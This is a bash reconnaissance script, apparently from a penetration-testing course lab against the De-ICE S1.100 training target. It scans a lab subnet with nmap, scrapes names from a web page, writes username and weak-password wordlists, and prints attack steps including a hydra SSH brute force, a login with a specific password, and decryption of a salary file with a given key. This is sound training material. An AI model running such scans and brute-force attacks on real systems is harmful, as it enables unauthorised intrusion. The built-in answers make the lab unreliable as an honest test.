#!/bin/bash
# Week 8 / De-ICE S1.100 — reconnaissance helper.
# Run inside the attacker container:  bash /home/hacker/tools/recon.sh

LAB="${LAB_DIR:-/home/hacker/lab}"
mkdir -p "$LAB"

echo "=== De-ICE S1.100 Reconnaissance ==="
echo "Target: Lab network 172.20.0.0/24 (service names: web, ssh-target, ftp, smtp, mail)"
echo ""

echo "[+] Step 1: Network Discovery"
echo "nmap -sn 172.20.0.0/24"
nmap -sn 172.20.0.0/24
echo ""

echo "[+] Step 2: Port Scanning Discovered Hosts"
echo "nmap -sC -sV web ssh-target ftp smtp mail"
nmap -sC -sV web ssh-target ftp smtp mail
echo ""

echo "[+] Step 3: Web Enumeration"
echo "curl -s http://web | grep -E '(Name|Email)'"
curl -s http://web | grep -E '(Name|Email)'
echo ""

echo "[+] Step 4: Generate Username List"
cat > "$LAB/users.txt" << 'EOF'
aadams
bbanter
ccoffee
ddeeds
eeikman
root
admin
EOF
echo "Created $LAB/users.txt with potential usernames"
echo ""

echo "[+] Step 5: Generate Password List"
cat > "$LAB/passwords.txt" << 'EOF'
password
password123
123456
admin
root
aadams
bbanter
ccoffee
ddeeds
eeikman
smadaa
retnabtb
eeffocc
sdeedd
namkie
company
deice
2003
2004
security
welcome
letmein
EOF
echo "Created $LAB/passwords.txt with common weak passwords and reversed names"
echo ""

echo "=== Ready for Exploitation ==="
echo "Next steps:"
echo "1. FTP anonymous download: curl -s ftp://anonymous:anonymous@ftp/incoming/salary_dec2003.csv.enc -o $LAB/salary_dec2003.csv.enc"
echo "2. SSH brute force: hydra -L $LAB/users.txt -P $LAB/passwords.txt ssh://ssh-target -t 4 -f"
echo "3. SSH access: sshpass -p smadaa ssh -o StrictHostKeyChecking=no aadams@ssh-target"
echo "4. Decrypt: openssl enc -aes-256-cbc -d -salt -in $LAB/salary_dec2003.csv.enc -out $LAB/salary_dec2003.csv -k HeadOfSecurity"
